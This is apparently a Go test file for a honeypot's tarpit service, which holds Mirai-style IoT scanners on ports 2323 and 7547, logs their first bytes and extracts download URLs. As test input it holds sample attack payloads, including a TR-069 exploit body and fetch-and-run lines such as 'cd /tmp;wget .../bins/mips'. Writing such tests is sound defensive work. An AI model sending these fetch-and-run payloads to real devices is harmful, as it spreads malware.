package services

import (
	"bytes"
	"context"
	"errors"
	"io"
	"net"
	"os"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"honeypot-agent/internal/models"
	"honeypot-agent/internal/shipper"
)

// What the tarpit sends, written out here rather than taken from tarpitDrips, so a change there shows.
var (
	telnetDripStream = strings.Repeat("\r\r\nGateway Linux 4.14\r\n\r", 100)
	tr069DripStream  = "HTTP/1.1 200 OK\r\n" + strings.Repeat("Pragma: no-cache\r\n", 100)
)

// startTarpit runs RunTarpit for port on a free local port, like startHTTP. stop ends it and waits
// until every session has ended, so by then all the events are written.
func startTarpit(t *testing.T, s *shipper.Shipper, port int) (addr string, stop func()) {
	t.Helper()
	free, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	addr = free.Addr().String()
	free.Close()

	ctx, cancel := context.WithCancel(context.Background())
	t.Cleanup(cancel)
	result := make(chan error, 1)
	go func() { result <- RunTarpit(ctx, addr, "tarpit-test", port, s) }()

	stop = func() {
		t.Helper()
		cancel()
		select {
		case err := <-result:
			if err != nil {
				t.Errorf("on shutdown RunTarpit should return nil, it returned %v", err)
			}
		case <-time.After(shutdownWait + time.Second):
			t.Fatal("RunTarpit did not stop")
		}
	}
	return addr, stop
}

// dialTarpit connects to the tarpit, retrying while it isn't listening yet. (A test connection just to
// see whether it listens would be a knock too: events, and a slot taken.)
func dialTarpit(t *testing.T, addr string) net.Conn {
	t.Helper()
	for start := time.Now(); ; time.Sleep(20 * time.Millisecond) {
		c, err := net.Dial("tcp", addr)
		if err == nil {
			t.Cleanup(func() { c.Close() })
			return c
		}
		if time.Since(start) > 2*time.Second {
			t.Fatalf("the tarpit is not listening: %v", err)
		}
	}
}

// readDrip reads what the tarpit sends until it closes the connection, or for at most within:
// the bytes, when each one arrived, and whether the server closed the connection.
func readDrip(c net.Conn, within time.Duration) (got []byte, at []time.Time, closed bool) {
	c.SetReadDeadline(time.Now().Add(within))
	buf := make([]byte, 256)
	for {
		n, err := c.Read(buf)
		now := time.Now()
		for _, b := range buf[:n] {
			got = append(got, b)
			at = append(at, now)
		}
		if err != nil {
			return got, at, !errors.Is(err, os.ErrDeadlineExceeded) // EOF, or reset
		}
	}
}

// closedWithin reports whether the server closed c within d (it reads and drops the drip meanwhile).
func closedWithin(c net.Conn, d time.Duration) bool {
	_, _, closed := readDrip(c, d)
	return closed
}

// setTarpitTimes shortens the tarpit's times for one test; the result puts them back.
func setTarpitTimes(listen, every, max time.Duration) (restore func()) {
	oldListen, oldEvery, oldMax := tarpitListenTime, tarpitDripEvery, tarpitMaxTime
	tarpitListenTime, tarpitDripEvery, tarpitMaxTime = listen, every, max
	return func() { tarpitListenTime, tarpitDripEvery, tarpitMaxTime = oldListen, oldEvery, oldMax }
}

// eventLog is a shipper output that also notes when each event was written. Safe to read while the
// tarpit runs (a bytes.Buffer is not).
type eventLog struct {
	mu    sync.Mutex
	lines []string
	times []time.Time
}

func (l *eventLog) Write(p []byte) (int, error) { // json.Encoder writes one event per call
	l.mu.Lock()
	defer l.mu.Unlock()
	l.lines = append(l.lines, string(p))
	l.times = append(l.times, time.Now())
	return len(p), nil
}

func (l *eventLog) String() string {
	l.mu.Lock()
	defer l.mu.Unlock()
	return strings.Join(l.lines, "")
}

// writtenAt is when the eventType event of the client on sourcePort was written (zero: not yet).
func (l *eventLog) writtenAt(eventType string, sourcePort int) time.Time {
	l.mu.Lock()
	defer l.mu.Unlock()
	for i, line := range l.lines {
		if strings.Contains(line, `"event_type":"`+eventType+`"`) &&
			strings.Contains(line, `"source_port":`+strconv.Itoa(sourcePort)+",") {
			return l.times[i]
		}
	}
	return time.Time{}
}

// waitWritten waits (at most within) until the event is written, and returns when it was.
func (l *eventLog) waitWritten(t *testing.T, eventType string, sourcePort int, within time.Duration) time.Time {
	t.Helper()
	for start := time.Now(); time.Since(start) < within; time.Sleep(5 * time.Millisecond) {
		if at := l.writtenAt(eventType, sourcePort); !at.IsZero() {
			return at
		}
	}
	t.Fatalf("no %s event from port %d within %v", eventType, sourcePort, within)
	return time.Time{}
}

// localPort is the client's port of c, the one the server sees as source_port.
func localPort(t *testing.T, c net.Conn) int {
	t.Helper()
	_, text, _ := net.SplitHostPort(c.LocalAddr().String())
	port, err := strconv.Atoi(text)
	if err != nil {
		t.Fatal(err)
	}
	return port
}

// tarpitSessions groups the events by client port, and checks that each connection is exactly a
// port_scan and then a session_end, with the same session_id and the fields every tarpit event has.
func tarpitSessions(t *testing.T, events []models.HoneypotEvent, port int) map[int][]models.HoneypotEvent {
	t.Helper()
	byClient := map[int][]models.HoneypotEvent{}
	for _, e := range events {
		byClient[e.SourcePort] = append(byClient[e.SourcePort], e)
		if e.Protocol != "TCP_RAW" || e.TargetPort != port || e.NodeID != "tarpit-test" || e.SourceIP != "127.0.0.1" {
			t.Errorf("%s: %s/%d, node %q, from %s (expected TCP_RAW/%d, tarpit-test, 127.0.0.1)",
				e.EventType, e.Protocol, e.TargetPort, e.NodeID, e.SourceIP, port)
		}
	}
	for client, session := range byClient {
		if len(session) != 2 || session[0].EventType != "port_scan" || session[1].EventType != "session_end" {
			t.Errorf("client port %d: %d events %v (expected port_scan, then session_end)", client, len(session), types(session))
			continue
		}
		if len(session[0].SessionID) != 16 || session[0].SessionID != session[1].SessionID {
			t.Errorf("client port %d: session_id %q, then %q (expected the same 16 hex characters)",
				client, session[0].SessionID, session[1].SessionID)
		}
		if session[1].PayloadDetails != nil {
			t.Errorf("client port %d: session_end with payload_details %+v", client, session[1].PayloadDetails)
		}
	}
	return byClient
}

func types(events []models.HoneypotEvent) []string {
	var result []string
	for _, e := range events {
		result = append(result, e.EventType)
	}
	return result
}

func eventTime(t *testing.T, e models.HoneypotEvent) time.Time {
	t.Helper()
	stamp, err := time.Parse(time.RFC3339, e.Timestamp)
	if err != nil {
		t.Fatal(err)
	}
	return stamp
}

// An exploit like the one Mirai variants send to TR-069 (7547): logged as a port_scan as soon as the
// first bytes are in (escaped, with the download URL found in them), while the client is still held.
func TestTarpitLogsFirstBytes(t *testing.T) {
	defer setTarpitTimes(300*time.Millisecond, 50*time.Millisecond, time.Minute)()
	var out eventLog
	addr, stop := startTarpit(t, shipper.NewShipper(&out, "", ""), 7547)

	payload := "POST /UD/act?1 HTTP/1.1\r\nHost: 127.0.0.1:7547\r\n\r\n" +
		"<NewNTPServer1>cd /tmp;wget http://203.0.113.7/bins/mips\n./mips</NewNTPServer1>\x00\xff\t\\"
	c := dialTarpit(t, addr)
	c.Write([]byte(payload))
	if closedWithin(c, 600*time.Millisecond) {
		t.Fatal("the connection was closed: it should be held after the first bytes")
	}
	scanned := out.waitWritten(t, "port_scan", localPort(t, c), time.Second)
	left := time.Now()
	c.Close()
	out.waitWritten(t, "session_end", localPort(t, c), time.Second)
	stop()

	if scanned.After(left) {
		t.Error("port_scan was written only after the client left (it should come once the first bytes are in)")
	}
	session := tarpitSessions(t, parseEvents(t, out.String()), 7547)[localPort(t, c)]
	if len(session) != 2 {
		t.Fatalf("expected the client's port_scan and session_end, got %v", types(session))
	}
	want := &models.PayloadDetails{
		RawData: `POST /UD/act?1 HTTP/1.1\r\nHost: 127.0.0.1:7547\r\n\r\n` +
			`<NewNTPServer1>cd /tmp;wget http://203.0.113.7/bins/mips\n./mips</NewNTPServer1>\x00\xff\t\\`,
		ExtractedURL: "http://203.0.113.7/bins/mips",
	}
	if got := session[0].PayloadDetails; got == nil || *got != *want {
		t.Errorf("payload_details:\n got  %+v\n want %+v", got, want)
	}
}

// Mirai waits for the server to speak first: a client that sends nothing is still held after
// tarpitListenTime, and logged then, without payload_details, with the time it connected. One that
// leaves at once is logged too.
func TestTarpitSilentClients(t *testing.T) {
	const listen = 300 * time.Millisecond
	defer setTarpitTimes(listen, 50*time.Millisecond, time.Minute)()
	var out eventLog
	addr, stop := startTarpit(t, shipper.NewShipper(&out, "", ""), 2323)

	dialing := time.Now()
	silent := dialTarpit(t, addr)
	connected := time.Now()
	if closedWithin(silent, 2*listen) {
		t.Fatal("the silent client was let go: it should be held past tarpitListenTime")
	}
	scanned := out.waitWritten(t, "port_scan", localPort(t, silent), time.Second)
	silent.Close()

	leaving := dialTarpit(t, addr)
	leaving.Close()
	out.waitWritten(t, "session_end", localPort(t, leaving), time.Second)
	stop()

	if d := scanned.Sub(connected); d > listen+300*time.Millisecond {
		t.Errorf("port_scan written %v after the connection (expected about tarpitListenTime, %v)", d, listen)
	}
	sessions := tarpitSessions(t, parseEvents(t, out.String()), 2323)
	if len(sessions) != 2 {
		t.Fatalf("%d connections logged (expected 2)", len(sessions))
	}
	for client, session := range sessions {
		if session[0].PayloadDetails != nil {
			t.Errorf("client port %d: payload_details %+v (expected none: nothing was sent)", client, session[0].PayloadDetails)
		}
	}
	// between the dial and well before the end of the wait (the timestamp is cut to whole milliseconds)
	stamp := eventTime(t, sessions[localPort(t, silent)][0])
	if stamp.Before(dialing.Truncate(time.Millisecond)) || stamp.After(connected.Add(listen/2)) {
		t.Errorf("port_scan timestamp %s, connected at %s: it should be the time of the knock",
			stamp.Format(time.RFC3339Nano), connected.UTC().Format(time.RFC3339Nano))
	}
}

// Only the first tarpitFirstBytes go into raw_data, and once they are in, port_scan doesn't wait
// for tarpitListenTime.
func TestTarpitFirstBytesLimit(t *testing.T) {
	defer setTarpitTimes(3*time.Second, 50*time.Millisecond, time.Minute)()
	var out eventLog
	addr, stop := startTarpit(t, shipper.NewShipper(&out, "", ""), 7547)

	c := dialTarpit(t, addr)
	sent := time.Now()
	c.Write(bytes.Repeat([]byte("A"), 3000))
	if d := out.waitWritten(t, "port_scan", localPort(t, c), 4*time.Second).Sub(sent); d > time.Second {
		t.Errorf("port_scan written %v after the bytes (tarpitFirstBytes were in: no need to wait)", d)
	}
	c.Close()
	stop()

	session := tarpitSessions(t, parseEvents(t, out.String()), 7547)[localPort(t, c)]
	if len(session) == 0 || session[0].PayloadDetails == nil {
		t.Fatalf("expected a port_scan with payload_details: %+v", session)
	}
	if raw := session[0].PayloadDetails.RawData; raw != strings.Repeat("A", tarpitFirstBytes) {
		t.Errorf("raw_data has %d bytes (expected the first %d)", len(raw), tarpitFirstBytes)
	}
}

// One byte right away, then one per tarpitDripEvery, until tarpitMaxTime: then the tarpit lets go.
func TestTarpitDripTiming(t *testing.T) {
	const every, max = 100 * time.Millisecond, time.Second
	defer setTarpitTimes(50*time.Millisecond, every, max)()
	var out eventLog
	addr, stop := startTarpit(t, shipper.NewShipper(&out, "", ""), 2323)

	dialing := time.Now()
	c := dialTarpit(t, addr)
	got, at, closed := readDrip(c, 3*time.Second)
	held := time.Since(dialing)
	stop()

	if !closed || held < max-50*time.Millisecond || held > max+600*time.Millisecond {
		t.Errorf("closed by the server: %v, after %v (expected after tarpitMaxTime, %v)", closed, held, max)
	}
	if len(got) < 9 || len(got) > 12 {
		t.Errorf("%d bytes in %v (expected 1 right away + 1 per %v)", len(got), max, every)
	}
	if !strings.HasPrefix(telnetDripStream, string(got)) {
		t.Errorf("sent %q (expected the start of %q)", got, telnetDripStream[:30])
	}
	if len(at) > 0 && at[0].Sub(dialing) > 50*time.Millisecond {
		t.Errorf("the first byte came %v after the dial (expected right away)", at[0].Sub(dialing))
	}
	for i := 1; i < len(at); i++ {
		if gap := at[i].Sub(at[i-1]); gap < every*6/10 || gap > every*25/10 {
			t.Errorf("byte %d came %v after the one before (expected about %v)", i, gap, every)
		}
	}

	session := tarpitSessions(t, parseEvents(t, out.String()), 2323)[localPort(t, c)]
	if len(session) == 2 {
		if d := eventTime(t, session[1]).Sub(eventTime(t, session[0])); d < max-50*time.Millisecond {
			t.Errorf("session_end - port_scan = %v (expected how long it was held, about %v)", d, max)
		}
	}
}

// What each port sends, after many bytes (start once, then repeat over and over).
func TestTarpitDripContent(t *testing.T) {
	for _, tt := range []struct {
		port   int
		stream string
		least  int // enough bytes to have gone around repeat at least twice
	}{
		{2323, telnetDripStream, 2*25 + 1},
		{7547, tr069DripStream, 17 + 2*18 + 1},
	} {
		t.Run(strconv.Itoa(tt.port), func(t *testing.T) {
			defer setTarpitTimes(10*time.Millisecond, 2*time.Millisecond, 400*time.Millisecond)()
			addr, stop := startTarpit(t, shipper.NewShipper(io.Discard, "", ""), tt.port)
			got, _, _ := readDrip(dialTarpit(t, addr), 3*time.Second)
			stop()
			if len(got) < tt.least || !strings.HasPrefix(tt.stream, string(got)) {
				t.Errorf("sent %d bytes: %q\nexpected at least %d bytes of %q", len(got), got, tt.least, tt.stream[:tt.least])
			}
		})
	}
}

// Mirai's scanner (scanner.c) logs in as soon as it sees a prompt: in its username / password /
// shell states, any of : > $ # % in what it got, or "ogin" / "enter" / "assword"; and an IAC
// (0xff) first moves it past its first state. The 2323 drip must give it none of these, ever: it is
// checked over two rounds, so a prompt can't form where repeat wraps around either.
func TestTarpitDripIsNoPrompt(t *testing.T) {
	drip := tarpitDrips[2323]
	var stream strings.Builder
	for i := 0; i < len(drip.start)+2*len(drip.repeat); i++ {
		stream.WriteByte(drip.byteAt(i))
	}
	text := stream.String()
	if text == "" || text[0] == 0xff {
		t.Fatalf("drip %q: it must start with a byte that isn't IAC", text)
	}
	if i := strings.IndexAny(text, ":>$#%"); i >= 0 {
		t.Errorf("drip %q has %q: Mirai takes it for a prompt", text, text[i])
	}
	for _, word := range []string{"ogin", "enter", "assword"} {
		if strings.Contains(text, word) {
			t.Errorf("drip %q has %q: Mirai takes it for a prompt", text, word)
		}
	}
	// the persona: it is our telnetd's greeting, the same text a scanner gets on port 23
	if !strings.HasSuffix(telnetGreeting, drip.repeat) || drip.start != "" {
		t.Errorf("drip %+v is not the text of telnetGreeting %q", drip, telnetGreeting)
	}
}

// A client that leaves ends its session at once, not at the next drip byte (when a write would fail).
func TestTarpitClientLeaves(t *testing.T) {
	defer setTarpitTimes(100*time.Millisecond, 2*time.Second, time.Minute)()
	var out eventLog
	addr, stop := startTarpit(t, shipper.NewShipper(&out, "", ""), 2323)

	c := dialTarpit(t, addr)
	out.waitWritten(t, "port_scan", localPort(t, c), time.Second)
	left := time.Now()
	c.Close()
	ended := out.waitWritten(t, "session_end", localPort(t, c), 6*time.Second)
	stop()

	if d := ended.Sub(left); d > 500*time.Millisecond {
		t.Errorf("session_end came %v after the client left (expected at once, not at the next drip)", d)
	}
	tarpitSessions(t, parseEvents(t, out.String()), 2323)
}

// A held client that keeps sending is let go after tarpitMaxInput more bytes.
func TestTarpitFloodingClient(t *testing.T) {
	defer setTarpitTimes(100*time.Millisecond, time.Second, time.Minute)()
	var out eventLog
	addr, stop := startTarpit(t, shipper.NewShipper(&out, "", ""), 7547)

	c := dialTarpit(t, addr)
	go c.Write(bytes.Repeat([]byte("A"), tarpitFirstBytes+tarpitMaxInput+10_000)) // fails once closed
	if !closedWithin(c, 2*time.Second) {
		t.Error("a client sending more than tarpitMaxInput is still held")
	}
	stop()

	session := tarpitSessions(t, parseEvents(t, out.String()), 7547)[localPort(t, c)]
	if len(session) == 0 || session[0].PayloadDetails == nil ||
		session[0].PayloadDetails.RawData != strings.Repeat("A", tarpitFirstBytes) {
		t.Errorf("expected a port_scan with the first %d bytes: %+v", tarpitFirstBytes, session)
	}
}

// One IP holds at most tarpitMaxPerIP tarpit connections (its own limit, not the services' 10); the
// extra one is closed without an event. On shutdown the held ones are closed at once and still logged,
// even those still waiting for their first bytes.
func TestTarpitLimitAndShutdown(t *testing.T) {
	defer setTarpitTimes(time.Minute, 50*time.Millisecond, time.Minute)()
	var out eventLog
	addr, stop := startTarpit(t, shipper.NewShipper(&out, "", ""), 7547)

	for i := 0; i < tarpitMaxPerIP; i++ {
		c := dialTarpit(t, addr)
		if closedWithin(c, 200*time.Millisecond) {
			t.Fatalf("connection %d of %d was refused", i+1, tarpitMaxPerIP)
		}
	}
	extra := dialTarpit(t, addr)
	if !closedWithin(extra, time.Second) {
		t.Fatalf("connection %d from one IP was accepted (the limit is %d)", tarpitMaxPerIP+1, tarpitMaxPerIP)
	}

	start := time.Now()
	stop()
	if d := time.Since(start); d > time.Second {
		t.Errorf("shutdown took %v (the held connections should be closed right away)", d)
	}
	if sessions := tarpitSessions(t, parseEvents(t, out.String()), 7547); len(sessions) != tarpitMaxPerIP {
		t.Errorf("%d connections logged (expected %d: the accepted ones, not the refused one)", len(sessions), tarpitMaxPerIP)
	}
}

// A port without a drip is a mistake in main.go: RunTarpit refuses it instead of crashing later.
func TestTarpitUnknownPort(t *testing.T) {
	ctx, cancel := context.WithTimeout(context.Background(), time.Second) // if it serves anyway: stop it, and fail
	defer cancel()
	err := RunTarpit(ctx, "127.0.0.1:0", "tarpit-test", 9999, shipper.NewShipper(io.Discard, "", ""))
	if err == nil || !strings.Contains(err.Error(), "9999") {
		t.Errorf("RunTarpit on a port without a drip returned %v (expected an error naming the port)", err)
	}
}

func TestTarpitPayload(t *testing.T) {
	tests := []struct {
		first   string
		raw     string
		url     string
		nothing bool
	}{
		{first: "", nothing: true},
		{first: "\x16\x03\x01\x02\x00\x01", raw: `\x16\x03\x01\x02\x00\x01`}, // a TLS ClientHello
		{first: "GET / HTTP/1.0\r\n\r\n", raw: `GET / HTTP/1.0\r\n\r\n`},
		// \r\n ends the URL: it is searched before escaping
		{first: "wget http://203.0.113.9/a.sh\r\nsh a.sh", raw: `wget http://203.0.113.9/a.sh\r\nsh a.sh`,
			url: "http://203.0.113.9/a.sh"},
		// like in the shell: wget without a scheme fetches over http
		{first: "cd /tmp; wget 203.0.113.9/b", raw: `cd /tmp; wget 203.0.113.9/b`, url: "http://203.0.113.9/b"},
		// a terminal escape sequence inside the URL comes out escaped, like raw_data
		{first: "tftp://203.0.113.9/\x1b[2Jx", raw: `tftp://203.0.113.9/\x1b[2Jx`, url: `tftp://203.0.113.9/\x1b[2Jx`},
	}
	for _, tt := range tests {
		got := tarpitPayload([]byte(tt.first))
		if tt.nothing {
			if got != nil {
				t.Errorf("%q: %+v (expected nil)", tt.first, got)
			}
			continue
		}
		if got == nil || got.RawData != tt.raw || got.ExtractedURL != tt.url {
			t.Errorf("%q:\n got  %+v\n want raw %q, url %q", tt.first, got, tt.raw, tt.url)
		}
	}
}

func TestEscapeBytes(t *testing.T) {
	tests := []struct{ in, want string }{
		{"", ""},
		{"GET / HTTP/1.0", "GET / HTTP/1.0"},
		{" ~", " ~"},                             // the first and last printable bytes
		{"\x1f\x7f", `\x1f\x7f`},                 // just outside them
		{"\r\n\t", `\r\n\t`},                     // the usual control characters, readable
		{`a\b`, `a\\b`},                          // so "\x41" sent as text can't pass for the byte 0x41
		{"\x00\x1b\x80\xff", `\x00\x1b\x80\xff`}, // NUL, ESC, high bytes
		{"ț", `\xc8\x9b`},                        // UTF-8 too: the bytes exactly as sent
		{`"'<>&;|$()`, `"'<>&;|$()`},             // JSON and the dashboard escape these
		{"\x16\x03\x01\x00\xa5\x01", `\x16\x03\x01\x00\xa5\x01`}, // TLS
	}
	for _, tt := range tests {
		if got := escapeBytes([]byte(tt.in)); got != tt.want {
			t.Errorf("escapeBytes(%q) = %q, want %q", tt.in, got, tt.want)
		}
	}
}
